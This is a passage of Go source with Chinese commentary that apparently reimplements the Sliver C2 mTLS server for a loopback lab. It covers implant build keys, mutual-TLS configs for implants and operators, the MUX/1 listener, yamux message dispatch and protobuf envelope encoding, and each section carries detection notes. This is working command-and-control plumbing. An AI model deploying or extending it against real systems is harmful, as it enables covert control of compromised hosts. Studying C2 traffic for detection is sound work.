	digest := sha256.Sum256(pub)
	keyID := binary.LittleEndian.Uint64(digest[:8])
	return keyID, pub, priv, nil
}

// loadBuildRecords：读取 db/implant_builds.jsonl 的全部构建记录；文件不存在返回空切片与 nil。
// 失败分支：权限拒绝 E_PERM，读取失败 E_INTERNAL，任意行 JSON 非法 E_VERIFY。
func loadBuildRecords(dbDir string) ([]implantBuild, error) {
	path := filepath.Join(dbDir, "implant_builds.jsonl")
	data, err := os.ReadFile(path)
	if err != nil {
		if errors.Is(err, os.ErrNotExist) {
			return nil, nil
		}
		if errors.Is(err, os.ErrPermission) {
			return nil, newErr(4, "E_PERM", "build record read denied")
		}
		return nil, newErr(2, "E_INTERNAL", "build record read failed")
	}
	var out []implantBuild
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		var b implantBuild
		if err := json.Unmarshal([]byte(line), &b); err != nil {
			return nil, newErr(3, "E_VERIFY", "invalid build record line")
		}
		out = append(out, b)
	}
	return out, nil
}

// ensureBuildRecord：若 db 中已有构建记录则返回第一条，否则生成随机 PeerPrivateKey 并追加一行记录。
// 输入 db 目录，返回构建记录或 E_INTERNAL/E_VERIFY/E_PERM。
func ensureBuildRecord(dbDir string) (implantBuild, error) {
	recs, err := loadBuildRecords(dbDir)
	if err != nil {
		return implantBuild{}, err
	}
	if len(recs) > 0 {
		return recs[0], nil
	}
	raw := make([]byte, 16)
	if _, err := rand.Read(raw); err != nil {
		return implantBuild{}, newErr(2, "E_INTERNAL", "generate peer key failed")
	}
	peerKey := hex.EncodeToString(raw)
	keyID, _, _, err := deriveImplantSigningKey(peerKey)
	if err != nil {
		return implantBuild{}, newErr(3, "E_VERIFY", "derive build signing key failed")
	}
	b := implantBuild{
		BuildID:         "lab-build-01",
		Name:            "cskf-lab-mtls",
		PeerPrivateKey:  peerKey,
		SigningKeyIDHex: fmt.Sprintf("%016x", keyID),
		CreatedAt:       time.Now().UTC().Format(time.RFC3339),
	}
	line, err := json.Marshal(b)
	if err != nil {
		return implantBuild{}, newErr(2, "E_INTERNAL", "marshal build record failed")
	}
	if err := os.MkdirAll(dbDir, 0700); err != nil {
		return implantBuild{}, newErr(4, "E_PERM", "create db dir denied")
	}
	// 构建记录含 PeerPrivateKey，权限 0600，仅当前用户可读；不入日志、不提交
	path := filepath.Join(dbDir, "implant_builds.jsonl")
	if err := os.WriteFile(path, append(line, '\n'), 0600); err != nil {
		return implantBuild{}, newErr(4, "E_PERM", "write build record failed")
	}
	return b, nil
}

// lookupImplantSigKey：按 keyID 查找植入体签名公钥；先查缓存，再扫描构建记录并回填缓存。
// 输入 db 目录与 keyID，返回公钥、是否命中缓存与错误；未命中或数据库错误返回错误。
func lookupImplantSigKey(dbDir string, keyID uint64) (ed25519.PublicKey, bool, error) {
	if cached, ok := mtlsImplantSigKeyCache.Load(keyID); ok {
		return cached.(ed25519.PublicKey), true, nil
	}
	builds, err := loadBuildRecords(dbDir)
	if err != nil {
		return nil, false, err
	}
	for _, b := range builds {
		buildKeyID, pub, _, derr := deriveImplantSigningKey(b.PeerPrivateKey)
		if derr != nil {
			// 单条构建记录缺少 PeerPrivateKey 时跳过，继续扫描其余记录
			continue
		}
		if buildKeyID == keyID {
			mtlsImplantSigKeyCache.Store(keyID, pub)
			return pub, false, nil
		}
	}
	return nil, false, errors.New("[mtls] unknown implant signature key")
}

// ensureEnvelopeServerKey：加载或生成服务器 raw 签名密钥；返回私钥、公钥与 keyID。
// 失败分支：已有文件无法解码、长度不符或公钥不匹配归 E_VERIFY，写文件失败归 E_PERM。
func ensureEnvelopeServerKey(certsDir string) (ed25519.PrivateKey, ed25519.PublicKey, uint64, error) {
	keyPath := filepath.Join(certsDir, "envelope-server.key")
	pubPath := filepath.Join(certsDir, "envelope-server.pub")
	if data, err := os.ReadFile(keyPath); err == nil {
		seed, derr := hex.DecodeString(strings.TrimSpace(string(data)))
		if derr != nil || len(seed) != ed25519.SeedSize {
			return nil, nil, 0, newErr(3, "E_VERIFY", "invalid envelope server key")
		}
		priv := ed25519.NewKeyFromSeed(seed)
		pub := priv.Public().(ed25519.PublicKey)
		pubData, perr := os.ReadFile(pubPath)
		if perr != nil {
			return nil, nil, 0, newErr(3, "E_VERIFY", "missing envelope server pubkey")
		}
		pubBytes, derr2 := hex.DecodeString(strings.TrimSpace(string(pubData)))
		if derr2 != nil || !bytes.Equal(pubBytes, pub) {
			return nil, nil, 0, newErr(3, "E_VERIFY", "envelope server key mismatch")
		}
		digest := sha256.Sum256(pub)
		return priv, pub, binary.LittleEndian.Uint64(digest[:8]), nil
	}
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		return nil, nil, 0, newErr(2, "E_INTERNAL", "generate envelope signing key failed")
	}
	if err := os.WriteFile(keyPath, []byte(hex.EncodeToString(priv.Seed())), 0600); err != nil {
		return nil, nil, 0, newErr(4, "E_PERM", "write envelope key failed")
	}
	// 显式 chmod，保证私钥种子文件仅当前用户可读
	if err := os.Chmod(keyPath, 0600); err != nil {
		return nil, nil, 0, newErr(4, "E_PERM", "chmod envelope key failed")
	}
	// 公钥文件只含 32 字节十六进制，便于客户端只读加载验证服务器出站信封
	if err := os.WriteFile(pubPath, []byte(hex.EncodeToString(pub)), 0644); err != nil {
		return nil, nil, 0, newErr(4, "E_PERM", "write envelope pub failed")
	}
	digest := sha256.Sum256(pub)
	return priv, pub, binary.LittleEndian.Uint64(digest[:8]), nil
}

// loadEnvelopeServerPub：读取 envelope-server.pub 并计算 keyID；缺失/非法归 E_NOT_FOUND/E_VERIFY。
func loadEnvelopeServerPub(certsDir string) (ed25519.PublicKey, uint64, error) {
	data, err := os.ReadFile(filepath.Join(certsDir, "envelope-server.pub"))
	if err != nil {
		return nil, 0, newErr(1, "E_NOT_FOUND", "missing envelope-server.pub; start server mode first")
	}
	pubBytes, err := hex.DecodeString(strings.TrimSpace(string(data)))
	if err != nil || len(pubBytes) != ed25519.PublicKeySize {
		return nil, 0, newErr(3, "E_VERIFY", "invalid envelope-server.pub")
	}
	pub := ed25519.PublicKey(pubBytes)
	digest := sha256.Sum256(pub)
	return pub, binary.LittleEndian.Uint64(digest[:8]), nil
}

// signRawBuf：生成 74 字节 raw 签名：LE uint16 算法号 0x6445 + LE uint64 keyID + 64 字节 Ed25519 签名。
// 输入私钥、keyID 与待签字节；返回新切片，不修改输入。
func signRawBuf(priv ed25519.PrivateKey, keyID uint64, data []byte) []byte {
	raw := make([]byte, minisignRawSigSize)
	binary.LittleEndian.PutUint16(raw[:2], uint16(minisignEdDSA))
	binary.LittleEndian.PutUint64(raw[2:10], keyID)
	copy(raw[10:], ed25519.Sign(priv, data))
	return raw
}

// verifyRawSig：校验 74 字节 raw 签名；长度、算法号、keyID 或 Ed25519 验证任一不符即返回错误。
func verifyRawSig(pub ed25519.PublicKey, wantKeyID uint64, rawSig, data []byte) error {
	if len(rawSig) != minisignRawSigSize {
		return fmt.Errorf("[mtls] raw signature length %d", len(rawSig))
	}
	if binary.LittleEndian.Uint16(rawSig[:2]) != minisignEdDSA {
		return errors.New("[mtls] unsupported signature algorithm")
	}
	if got := binary.LittleEndian.Uint64(rawSig[2:10]); got != wantKeyID {
		return fmt.Errorf("[mtls] signature key id mismatch: %d", got)
	}
	if !ed25519.Verify(pub, data, rawSig[10:]) {
		return errors.New("[mtls] invalid signature")
	}
	return nil
}
```

条件：见卡头前提；本段只在实验目录读写自有构建记录与签名密钥；`implant_builds.jsonl` 与 `envelope-server.key` 权限 0600；不读取真实 Sliver 数据库或私钥。
检测/噪声：生成/读取 `db/implant_builds.jsonl`、`certs/envelope-server.*` 属本地文件操作，可被文件审计或 Sysmon 11 看到；`lookupImplantSigKey` 命中缓存时为纯内存操作，无独立系统事件。

### 7. 植入体与操作员 TLS 配置

本段把材料组装成与上游等效的 `tls.Config`：`buildImplantServerTLSConfig` 对应 `getServerTLSConfig`，以 `MtlsImplantCA` 建 `ClientCAs`/`RootCAs`，设 `ClientAuth: tls.RequireAndVerifyClientCert`、`MinVersion: tls.VersionTLS13`；`buildOperatorServerTLSConfig` 对应 `getOperatorServerTLSConfig`，以 `OperatorCA` 建池并注册 `VerifyConnection` 调 `validateOperatorClientCertificate`；两个客户端配置分别信任服务端 CA 并携带自己的客户端证书。

```go
// mTLS会话与证书.go 第 7/13 段：植入体与操作员 TLS 配置
// certPool：把单张 CA 证书包成 x509.CertPool；输入非空证书，返回新池。
func certPool(ca *x509.Certificate) *x509.CertPool {
	pool := x509.NewCertPool()
	pool.AddCert(ca)
	return pool
}

// buildImplantServerTLSConfig：构造植入体 mTLS 服务端配置，对应上游 getServerTLSConfig(host)。
// 上游用 certs.MtlsImplantCA 建 ClientCAs 与 RootCAs，服务端证书由 certs.MtlsServerCA 签发。
func buildImplantServerTLSConfig(mat *labMaterial) *tls.Config {
	pool := certPool(mat.ImplantCACert)
	return &tls.Config{
		RootCAs:      pool, // 上游同时设置；服务端握手校验客户端链实际使用 ClientCAs
		ClientAuth:   tls.RequireAndVerifyClientCert,
		ClientCAs:    pool,
		Certificates: []tls.Certificate{mat.TLSServerCert},
		MinVersion:   tls.VersionTLS13, // Sliver 强制 TLS 1.3，不提供降级开关
	}
}

// buildOperatorServerTLSConfig：构造操作员 mTLS 服务端配置，对应上游 getOperatorServerTLSConfig。
// 输入材料，返回 tls.Config；ClientCAs 使用 OperatorCA，VerifyConnection 追加操作员证书校验。
func buildOperatorServerTLSConfig(mat *labMaterial) *tls.Config {
	pool := certPool(mat.OperatorCACert)
	return &tls.Config{
		RootCAs:      pool,
		ClientAuth:   tls.RequireAndVerifyClientCert,
		ClientCAs:    pool,
		Certificates: []tls.Certificate{mat.OperatorServerCert},
		MinVersion:   tls.VersionTLS13,
		VerifyConnection: func(state tls.ConnectionState) error {
			// 上游调用 certs.ValidateOperatorClientCertificate(state.PeerCertificates)；
			// 其实现未归档（待核实），本实验在校验链后要求操作员证书 CN 以 operator- 开头。
			return validateOperatorClientCertificate(state.PeerCertificates)
		},
	}
}

// validateOperatorClientCertificate：操作员客户端证书的本地替代校验。
// 输入 TLS 已完成链校验的 PeerCertificates；空链、空 CN 或 CN 不以 operator- 开头返回错误。
func validateOperatorClientCertificate(peers []*x509.Certificate) error {
	if len(peers) == 0 {
		return errors.New("[operator] no client certificate")
	}
	leaf := peers[0]
	cn := leaf.Subject.CommonName
	if cn == "" || !strings.HasPrefix(cn, "operator-") {
		return errors.New("[operator] certificate subject CN is not an operator identity")
	}
	return nil
}

// buildImplantClientTLSConfig：植入体客户端配置；客户端证书由 MtlsImplantCA 签发，RootCAs 信任 MtlsServerCA。
// 失败分支不在本函数内发生；握手失败由调用方归 E_VERIFY 或 E_NET。
func buildImplantClientTLSConfig(mat *labMaterial, host string) *tls.Config {
	return &tls.Config{
		RootCAs:      certPool(mat.ServerCACert),
		Certificates: []tls.Certificate{mat.ImplantClientCert},
		MinVersion:   tls.VersionTLS13,
		ServerName:   host,
	}
}

// buildOperatorClientTLSConfig：操作员客户端配置；客户端证书 CN=operator-lab，RootCAs 信任 OperatorCA。
func buildOperatorClientTLSConfig(mat *labMaterial, host string) *tls.Config {
	return &tls.Config{
		RootCAs:      certPool(mat.OperatorCACert),
		Certificates: []tls.Certificate{mat.OperatorClientCert},
		MinVersion:   tls.VersionTLS13,
		ServerName:   host,
	}
}
```

条件：见卡头前提；本段另需 `lib/mtls-server-ca.crt`、`mtls-implant-ca.crt`、`operator-ca.crt` 与对应叶证书已由 `server` 模式生成；仅本机回环 TLS 握手。
检测/噪声：配置本身不产生事件；进入握手后服务端要求客户端证书（TLS 1.3 下证书消息加密），证书链错误或客户端缺少证书会在 Server/Client 侧产生 TLS alert 与握手失败日志。

### 8. 监听、accept 循环与 `MUX/1` 前言检查

本段定义 `implantConnection`（模拟 `core.ImplantConnection` 的发送通道、关闭广播与最后消息时间）、panic 保护、`StartMutualTLSListener`、`acceptSliverConnections` 与 `handleSliverConnection`。`StartMutualTLSListener` 用 `tls.Listen` 包装植入体 TLS 配置并启动 accept 循环；`handleSliverConnection` 用 `bufio.Peek(5)` 检查 `MUX/1`，命中则 `Discard` 后把缓冲连接交给 yamux，缺失则记 WARN 并拒绝。

```go
// mTLS会话与证书.go 第 8/13 段：监听、accept 循环与 MUX/1 前言检查
// guardPanic：goroutine 的 recover 兜底，把 panic 转为 ERROR 日志；输入事件名与位置，无返回值。
func guardPanic(event, where string) {
	if r := recover(); r != nil {
		logEvent("ERROR", event, "", "", 2, "recovered panic in "+where, fmt.Sprintf("E_INTERNAL: %v", r), "", -1, -1)
	}
}

// implantConnection：模拟 core.ImplantConnection；Send 供 handler 投递响应，done 在关闭时广播。
type implantConnection struct {
	ID          string // 注册后为 16 位小写十六进制会话 ID，未注册时为空串
	Transport   string // 固定 mtls（对照 consts.MtlsStr）
	RemoteAddr  string // 对端 IP:端口
	Send        chan *labEnvelope
	done        chan struct{}
	closeOnce   sync.Once
	mu          sync.Mutex
	lastMessage time.Time
}

// newImplantConnection：创建连接状态；Send 缓冲 16 条，done 由 Close 关闭。
func newImplantConnection(transport, remote string) *implantConnection {
	return &implantConnection{
		Transport:  transport,
		RemoteAddr: remote,
		Send:       make(chan *labEnvelope, 16),
		done:       make(chan struct{}),
	}
}

// Done：返回关闭广播通道，供 yamux watcher 与 handler 检查连接是否结束。
func (c *implantConnection) Done() <-chan struct{} { return c.done }

// Close：幂等关闭 done 通道，通知 yamux 会话与所有等待者退出。
func (c *implantConnection) Close() { c.closeOnce.Do(func() { close(c.done) }) }

// UpdateLastMessage：记录最近一次有效信封时间；仅进程内状态，不上报。
func (c *implantConnection) UpdateLastMessage() {
	c.mu.Lock()
	c.lastMessage = time.Now().UTC()
	c.mu.Unlock()
}

// DeliverResponse：接收 ID != 0 的响应信封；实验程序只记 DEBUG 日志，不执行响应回调表。
func (c *implantConnection) DeliverResponse(env *labEnvelope) {
	logEvent("DEBUG", "mtls.response_delivered", c.ID, "", 0,
		fmt.Sprintf("response envelope delivered: id=%d", env.ID), "", c.RemoteAddr, len(env.Data), -1)
}

// Enqueue：把 handler 响应放入 Send 通道，最多等待 5 秒；连接关闭或超时返回错误。
func (c *implantConnection) Enqueue(env *labEnvelope) error {
	if env == nil {
		return nil
	}
	timer := time.NewTimer(5 * time.Second)
	defer timer.Stop()
	select {
	case c.Send <- env:
		return nil
	case <-c.Done():
		return errors.New("connection closed before enqueue")
	case <-timer.C:
		return errors.New("enqueue timeout")
	}
}

// StartMutualTLSListener：对应上游 StartMutualTLSListener；构造植入体 TLS 配置并 tls.Listen。
// 输入运行时（配置与材料），返回监听器或绑定错误（调用方按 E_PERM/E_NET 归类）。
func StartMutualTLSListener(rt *labRuntime) (net.Listener, error) {
	addr := net.JoinHostPort(rt.cfg.Host, strconv.Itoa(int(rt.cfg.MTLSPort)))
	tlsCfg := buildImplantServerTLSConfig(rt.mat)
	ln, err := tls.Listen("tcp", addr, tlsCfg)
	if err != nil {
		return nil, err
	}
	logEvent("INFO", "mtls.listener_start", "", "", 0,
		fmt.Sprintf("Starting raw TCP/mTLS listener on %s (min_tls=TLS1.3 client_auth=RequireAndVerifyClientCert)", addr),
		"", addr, -1, -1)
	// 接受循环在独立 goroutine 中运行，关闭监听器即退出（net.OpError Op == accept）
	go acceptSliverConnections(rt, ln)
	return ln, nil
}

// acceptSliverConnections：对应上游同名函数；循环 Accept，关闭监听器时退出，其他错误记日志后继续。
func acceptSliverConnections(rt *labRuntime, ln net.Listener) {
	defer guardPanic("mtls.handle_panic", "acceptSliverConnections")
	for {
		conn, err := ln.Accept()
		if err != nil {
			var opErr *net.OpError
			// 监听器被用户关闭时 Accept 返回 Op=="accept" 的 net.OpError，正常退出循环
			if errors.As(err, &opErr) && opErr.Op == "accept" {
				logEvent("INFO", "mtls.listener_stop", "", "", 0, "listener closed; accept loop exit", "", "", -1, -1)
				break
			}
			logEvent("ERROR", "mtls.accept_failed", "", "", 2, "Accept failed", "E_NET: "+err.Error(), "", -1, -1)
			continue
		}
		go handleSliverConnection(rt, conn)
	}
}

// handleSliverConnection：对应上游同名函数；Peek("MUX/1") 命中进 yamux，缺失记 warn 并拒绝。
// 输入运行时与已接受的 TLS 连接；无返回值；无论路径如何都在 defer 中关闭连接与会话状态。
func handleSliverConnection(rt *labRuntime, conn net.Conn) {
	defer guardPanic("mtls.handle_panic", "handleSliverConnection")
	logEvent("INFO", "mtls.accept", "", "", 0,
		fmt.Sprintf("Accepted incoming connection: %s", conn.RemoteAddr()), "", conn.RemoteAddr().String(), -1, -1)
	implantConn := newImplantConnection("mtls", conn.RemoteAddr().String())
	defer func() {
		logEvent("DEBUG", "mtls.close", implantConn.ID, "", 0, "mtls connection closing", "", conn.RemoteAddr().String(), -1, -1)
		conn.Close()
		implantConn.Close()
	}()
	br := bufio.NewReader(conn)
	bufferedConn := &mtlsBufferedConn{Conn: conn, r: br}
	// 取 5 字节前言：TLS 握手也在这次读取中完成；出错或非 MUX/1 都进入 legacy 拒绝分支
	preface, err := br.Peek(len(mtlsYamuxPrefaceBytes))
	if err == nil && bytes.Equal(preface, mtlsYamuxPrefaceBytes) {
		// 丢弃前言后进入 yamux，未读的其余字节由 bufferedConn 的 bufio.Reader 保留
		if _, derr := br.Discard(len(mtlsYamuxPrefaceBytes)); derr != nil {
			logEvent("ERROR", "mtls.preface_discard_failed", "", "", 2, "Failed to discard yamux preface",
				"E_NET: "+derr.Error(), conn.RemoteAddr().String(), -1, -1)
			return
		}
		handleSliverConnectionYamux(rt, bufferedConn, implantConn)
		return
	}
	logEvent("WARN", "mtls.legacy_rejected", "", "", 3,
		fmt.Sprintf("Rejecting legacy mtls connection (missing yamux preface) from %s", conn.RemoteAddr()),
		"E_FRAME: missing MUX/1 preface", conn.RemoteAddr().String(), -1, -1)
}

// mtlsBufferedConn：保留 Peek 后未消费字节的连接包装；Read 委托给 bufio.Reader。
type mtlsBufferedConn struct {
	net.Conn
	r *bufio.Reader
}

// Read：从缓冲读取器取数据，保证 Peek 过的字节不会丢失。
func (c *mtlsBufferedConn) Read(p []byte) (int, error) { return c.r.Read(p) }
```

条件：见卡头前提；本段另需 `<C2_HOST>:<MTLS_PORT>` 绑定可用；建议端口 ≥1024 避免管理员权限；`MUX/1` 缺失分支由 `--mode client --legacy-no-preface` 触发。
检测/噪声：服务端在回环端口监听并接受 TCP 连接；TLS 握手完成后检查 `MUX/1` 属应用层密文，未配置 `KeyLogWriter` 时网络侧不可见；accept 失败与 legacy 拒绝产生程序日志，不产生系统配置改动。

### 9. yamux 会话、并发信号量与消息分发

本段实现 `handleSliverConnectionYamuxWithDispatch`：用 `yamux.Server(conn, nil)` 建立会话，`done`/`closeDone`（`sync.Once`）在连接关闭、会话错误或读流失败时统一关会话；`streamSem`（容量 128）限制入站并发流，`sendSem`（容量 64）限制出站并发流。accept 循环每条流只读一个信封：`ID != 0` 交 `DeliverResponse`，`ID == 0` 按 `Type` 查 handler 并投递响应；sender 循环从 `implantConn.Send` 取信封，新开 yamux 流并用 `socketWriteEnvelope` 写出。

```go
// mTLS会话与证书.go 第 9/13 段：yamux 会话、并发信号量与消息分发
// serverHandler：消息分发处理函数原型；接收运行时、连接与入站信封，返回待发响应或 nil。
type serverHandler func(*labRuntime, *implantConnection, *labEnvelope) *labEnvelope

// handleSliverConnectionYamux：在默认参数下调用 WithDispatch，对应上游同名包装函数。
func handleSliverConnectionYamux(rt *labRuntime, conn net.Conn, implantConn *implantConnection) {
	handleSliverConnectionYamuxWithDispatch(rt, conn, implantConn, rt.handlers, nil, nil)
}

// handleSliverConnectionYamuxWithDispatch：对应上游同名函数；输入已丢弃 MUX/1 的连接与连接状态。
// beforeDispatch/afterStream 为测试钩子，正常运行时为 nil；无返回值，阻塞直到 done 关闭。
func handleSliverConnectionYamuxWithDispatch(rt *labRuntime, conn net.Conn, implantConn *implantConnection,
	handlers map[uint32]serverHandler, beforeDispatch func(), afterStream func()) {
	defer guardPanic("mtls.connection_panic", "handleSliverConnectionYamuxWithDispatch")
	// 输入连接已完成 TLS 握手与 MUX/1 前言消费，yamux.Server 使用默认配置
	session, err := yamux.Server(conn, nil)
	if err != nil {
		logEvent("ERROR", "mtls.yamux_init_failed", implantConn.ID, "", 2, "Failed to initialize yamux session",
			"E_NET: "+err.Error(), implantConn.RemoteAddr, -1, -1)
		return
	}
	defer session.Close()
	// done 关闭表示会话结束；closeDone 同时关 done 与 session，供读流错误、写流错误与连接关闭复用
	done := make(chan struct{})
	var doneOnce sync.Once
	closeDone := func() {
		doneOnce.Do(func() {
			close(done)
			session.Close()
		})
	}
	// 监听 implantConn.Done()：外部关闭连接时广播 closeDone；done 先关闭则退出 watcher
	go func() {
		select {
		case <-implantConn.Done():
			closeDone()
		case <-done:
		}
	}()
	// 两条信号量限制并发：入站流最多 128，出站发送最多 64，与上游常量一致
	streamSem := make(chan struct{}, mtlsYamuxMaxConcurrentStreams)
	sendSem := make(chan struct{}, mtlsYamuxMaxConcurrentSends)
	// 入站 acc 循环：每条流只承载一条带签名信封的消息
	go func() {
		defer guardPanic("mtls.yamux_accept_panic", "mtls yamux accept loop")
		defer closeDone()
		for {
			stream, err := session.Accept()
			if err != nil {
				// 会话正常 EOF 不记错误；其他错误记日志后关闭整个会话
				if !errors.Is(err, io.EOF) {
					logEvent("ERROR", "mtls.yamux_accept_failed", implantConn.ID, "", 2,
						"yamux accept error", "E_NET: "+err.Error(), implantConn.RemoteAddr, -1, -1)
				}
				return
			}
			// 先取 streamSem 名额；done 已关闭则丢弃新流并返回
			select {
			case streamSem <- struct{}{}:
			case <-done:
				stream.Close()
				return
			}
			go func(stream net.Conn) {
				defer func() { <-streamSem }()
				if afterStream != nil {
					defer afterStream()
				}
				defer guardPanic("mtls.stream_panic", "mtls yamux stream")
				defer stream.Close()
				// 读取并向验签 74 字节签名头 + uint32 LE 长度 + protobuf 信封
				env, err := socketReadEnvelope(rt, stream)
				if err != nil {
					rc, short := classifyEnvelopeErr(err)
					logEvent("ERROR", "mtls.stream_read_failed", implantConn.ID, "", rc,
						"Stream read error", short+": "+err.Error(), implantConn.RemoteAddr, -1, -1)
					closeDone()
					return
				}
				if beforeDispatch != nil {
					beforeDispatch()
				}
				// 连接已关闭则不再分发；更新最后消息时间
				select {
				case <-implantConn.Done():
					return
				default:
				}
				implantConn.UpdateLastMessage()
				// ID != 0 是响应信封，投递到 ImplantConnection 并结束本流
				if env.ID != 0 {
					implantConn.DeliverResponse(env)
					return
				}
				if handler, ok := handlers[env.Type]; ok {
					logEvent("DEBUG", "mtls.message_dispatch", implantConn.ID, "", 0,
						fmt.Sprintf("Received new mtls message type %d data_bytes=%d", env.Type, len(env.Data)),
						"", implantConn.RemoteAddr, len(env.Data), -1)
					// handler 在独立 goroutine 执行，响应放 Send 通道交由 sender 循环开流写回
					go func(env *labEnvelope) {
						defer guardPanic("mtls.handler_panic", "mtls message handler")
						select {
						case <-implantConn.Done():
							return
						case <-done:
							return
						default:
						}
						resp := handler(rt, implantConn, env)
						if resp != nil {
							if qerr := implantConn.Enqueue(resp); qerr != nil {
								logEvent("ERROR", "mtls.enqueue_failed", implantConn.ID, "", 2,
									"enqueue response envelope failed", "E_NET: "+qerr.Error(), implantConn.RemoteAddr, -1, -1)
								implantConn.Close()
							}
						}
					}(env)
				}
			}(stream)
		}
	}()
	// sender 循环：从 Send 取信封，取 sendSem 名额后为每条信封 session.Open 新流写回
	go func() {
		defer guardPanic("mtls.sender_panic", "mtls yamux sender loop")
		defer closeDone()
		for {
			select {
			case <-implantConn.Done():
				return
			case env := <-implantConn.Send:
				select {
				case <-implantConn.Done():
					return
				case <-done:
					return
				default:
				}
				if env == nil {
					continue
				}
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func(env *labEnvelope) {
					defer func() { <-sendSem }()
					defer guardPanic("mtls.sender_stream_panic", "mtls yamux sender stream")
					stream, err := session.Open()
					if err != nil {
						logEvent("ERROR", "mtls.yamux_open_failed", implantConn.ID, "", 2,
							"yamux open stream error", "E_NET: "+err.Error(), implantConn.RemoteAddr, -1, -1)
						closeDone()
						return
					}
					defer stream.Close()
					if werr := socketWriteEnvelope(rt, stream, env); werr != nil {
						logEvent("ERROR", "mtls.stream_write_failed", implantConn.ID, "", 2,
							"Stream write failed", "E_NET: "+werr.Error(), implantConn.RemoteAddr, -1, -1)
						closeDone()
						return
					}
					logEvent("DEBUG", "mtls.stream_written", implantConn.ID, "", 0,
						fmt.Sprintf("sent envelope id=%d type=%d bytes=%d", env.ID, env.Type, len(env.Data)),
						"", implantConn.RemoteAddr, len(env.Data), -1)
				}(env)
			case <-done:
				return
			}
		}
	}()
	// 主 goroutine 阻塞直到会话关闭，确保 defer session.Close 在退出前执行
	<-done
}
```

条件：见卡头前提；本段运行于已通过 TLS 1.3 双向认证且发送 `MUX/1` 的连接上；`yamux.Server` 默认配置下每流单帧，读流出错即终止整条会话。
检测/噪声：启用 KeyLogWriter 解密后可见每条信封独占一条 yamux 流：先服务端收到客户端打开的流再回开新流；并发流数量受 128 上限约束，服务端出站并发发送受 64 上限约束；每条流写完即关闭，可形成短流分布与 RST/FIN 模式。

### 10. Envelope 与 Register 的 protobuf 编解码

本段用 `google.golang.org/protobuf/encoding/protowire` 手工编解码 `sliverpb.Envelope`（字段 1 `ID` varint、2 `Type` varint、3 `Data` bytes、4 `UnknownMessageType` varint）与 `Register` 中本卡用到的字段（1 `Name`、2 `Hostname`、3 `Uuid`、7 `Os`、8 `Arch`、11 `ActiveC2`，均为 string），未知字段按 wire type 跳过，类型不符或截断返回错误。真实生成代码以 `.proto` 为准，字段号与 wire type 一致。

```go
// mTLS会话与证书.go 第 10/13 段：Envelope 与 Register 的 protobuf 编解码
// labEnvelope：与 sliverpb.Envelope 字段号一致的本地结构；ID 非 0 表示响应信封。
type labEnvelope struct {
	ID                 int64
	Type               uint32
	Data               []byte
	UnknownMessageType bool
}

// labRegister：只保留本卡审计与日志需要的 Register 字段；字段号按 sliver.proto 映射。
type labRegister struct {
	Name     string // 字段 1
	Hostname string // 字段 2
	Uuid     string // 字段 3，注册后作为 D02 session_id（16 位小写十六进制）
	Os       string // 字段 7
	Arch     string // 8
	ActiveC2 string // 字段 11，如 mtls://127.0.0.1:8888，传输类型最直接证据
}

// encodeEnvelope：按 protobuf wire format 编码 Envelope；零值字段省略，返回新字节切片。
func encodeEnvelope(env *labEnvelope) ([]byte, error) {
	if env == nil {
		return nil, errors.New("nil envelope")
	}
	var b []byte
	// 字段 1：int64 ID，可变长整数；0 时按 protobuf 默认值省略
	if env.ID != 0 {
		b = protowire.AppendTag(b, 1, protowire.VarintType)
		b = protowire.AppendVarint(b, uint64(env.ID))
	}
	// 字段 2：uint32 Type，可变长整数
	if env.Type != 0 {
		b = protowire.AppendTag(b, 2, protowire.VarintType)
		b = protowire.AppendVarint(b, uint64(env.Type))
	}
	// 字段 3：bytes Data，长度前缀字节串
	if len(env.Data) > 0 {
		b = protowire.AppendTag(b, 3, protowire.BytesType)
		b = protowire.AppendBytes(b, env.Data)
	}
	// 字段 4：bool UnknownMessageType，仅 true 时编码为 1
	if env.UnknownMessageType {
		b = protowire.AppendTag(b, 4, protowire.VarintType)
		b = protowire.AppendVarint(b, 1)
	}
	return b, nil
}

// decodeEnvelope：解析 protobuf 字节为 labEnvelope；未知字段按 wire type 跳过，损坏或类型不符返回错误。
func decodeEnvelope(data []byte) (*labEnvelope, error) {
	env := &labEnvelope{}
	for len(data) > 0 {
		num, typ, n := protowire.ConsumeTag(data)
		if n < 0 {
			return nil, errors.New("invalid envelope tag")
		}
		data = data[n:]
		switch num {
		case 1:
			// ID 必须是 varint；ConsumeVarint 失败返回负值
			if typ != protowire.VarintType {
				return nil, errors.New("envelope ID has wrong wire type")
			}
			v, m := protowire.ConsumeVarint(data)
			if m < 0 {
				return nil, errors.New("invalid envelope ID")
			}
			env.ID = int64(v)
			data = data[m:]
		case 2:
			if typ != protowire.VarintType {
				return nil, errors.New("envelope Type has wrong wire type")
			}
			v, m := protowire.ConsumeVarint(data)
			if m < 0 {
				return nil, errors.New("invalid envelope Type")
			}
			env.Type = uint32(v)
			data = data[m:]
		case 3:
			// Data 复制一份，避免引用上游缓冲导致生命周期问题
			if typ != protowire.BytesType {
				return nil, errors.New("envelope Data has wrong wire type")
			}
			v, m := protowire.ConsumeBytes(data)
			if m < 0 {
				return nil, errors.New("invalid envelope Data")
			}
			env.Data = append([]byte(nil), v...)
			data = data[m:]
		case 4:
			if typ != protowire.VarintType {
				return nil, errors.New("envelope UnknownMessageType has wrong wire type")
			}
			v, m := protowire.ConsumeVarint(data)
			if m < 0 {
				return nil, errors.New("invalid envelope UnknownMessageType")
			}
			env.UnknownMessageType = v != 0
			data = data[m:]
		default:
			// 未知字段：按 wire type 消费整个值，保证后续字段仍可解析
			m := protowire.ConsumeFieldValue(num, typ, data)
			if m < 0 {
				return nil, errors.New("invalid unknown envelope field")
			}
			data = data[m:]
		}
	}
	return env, nil
}

// encodeRegister：编码 Register 的 6 个 string 字段；空字符串省略，返回新字节切片。
func encodeRegister(reg *labRegister) []byte {
	var b []byte
	// add 把非空字符串作为 field 的 LEN 值追加；字段号直接对应 sliver.proto
	add := func(field protowire.Number, s string) {
		if s == "" {
			return
		}
		b = protowire.AppendTag(b, field, protowire.BytesType)
		b = protowire.AppendString(b, s)
	}
	add(1, reg.Name)
	add(2, reg.Hostname)
	add(3, reg.Uuid)
	add(7, reg.Os)
	add(8, reg.Arch)
	add(11, reg.ActiveC2)
	return b
}

// decodeRegister：解析 Register 子集；未知字段跳过；用于服务端读取 ActiveC2/Uuid 并写审计。
func decodeRegister(data []byte) (*labRegister, error) {
	reg := &labRegister{}
